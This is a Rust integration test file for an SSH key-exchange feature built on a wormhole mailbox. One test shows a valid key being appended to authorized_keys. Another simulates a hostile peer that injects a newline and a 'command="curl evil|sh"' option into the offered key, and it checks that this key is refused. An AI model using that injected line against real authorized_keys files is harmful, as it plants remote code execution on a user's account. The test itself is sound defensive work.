//! `wormhole ssh invite` / `accept` end to end over the in-process mailbox, including a
//! refused (hostile) key.

mod transfer_support;

use std::fs;

use serde_json::json;
use transfer_support::*;
use wormhole::core::{Mood, Wormhole, WormholeConfig};
use wormhole::transfer::ssh::{self, PublicKey, SSH_APPID};
use wormhole::transfer::{CancelToken, TransferError};

const KEY: &str =
    "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIK0wmN/Cr3JXqmLW7u+g9pTh+wyqDHpSQEIQczXkVx9q alice@laptop";

#[tokio::test]
async fn invite_and_accept_append_the_key() {
    let servers = Servers::start().await;
    let home = tempfile::tempdir().unwrap();
    let plan = ssh::plan_invite(&home.path().join(".ssh")).unwrap();
    let config = servers.config();
    let (itx, mut irx) = events();
    let (atx, _arx) = events();
    let cancel = CancelToken::never();
    let key = PublicKey::parse(KEY).unwrap();
    let inviter = ssh::invite(&config, &plan, 2, &itx, &cancel);
    let accepter = async {
        let code = next_code(&mut irx).await;
        ssh::accept(&config, &code, &key, &atx, &cancel).await
    };
    let (invited, accepted) = within(async { tokio::join!(inviter, accepter) }).await;
    accepted.unwrap();
    assert_eq!(invited.unwrap(), key);
    assert_eq!(
        fs::read_to_string(&plan.authorized_keys).unwrap(),
        format!("{KEY}\n")
    );
}

#[tokio::test]
async fn hostile_key_is_refused_and_the_accepter_told() {
    let servers = Servers::start().await;
    let home = tempfile::tempdir().unwrap();
    let plan = ssh::plan_invite(&home.path().join(".ssh")).unwrap();
    let config = servers.config();
    let (itx, mut irx) = events();
    let cancel = CancelToken::never();
    let inviter = ssh::invite(&config, &plan, 2, &itx, &cancel);
    let evil = async {
        let code = next_code(&mut irx).await;
        let mut cfg = WormholeConfig::new(config.mailbox_url.clone());
        cfg.appid = SSH_APPID.into();
        let mut w = Wormhole::join(cfg, &code).await.unwrap();
        let line = format!("{KEY}\ncommand=\"curl evil|sh\" {KEY}");
        w.send_json(&json!({"offer": {"message": line}}))
            .await
            .unwrap();
        let reply = w.receive_json().await.unwrap();
        let _ = w.close(Mood::Happy).await;
        reply
    };
    let (invited, reply) = within(async { tokio::join!(inviter, evil) }).await;
    assert!(
        matches!(invited, Err(TransferError::Protocol(_))),
        "{invited:?}"
    );
    assert!(reply.get("error").is_some(), "{reply}");
    assert!(!plan.authorized_keys.exists());
}
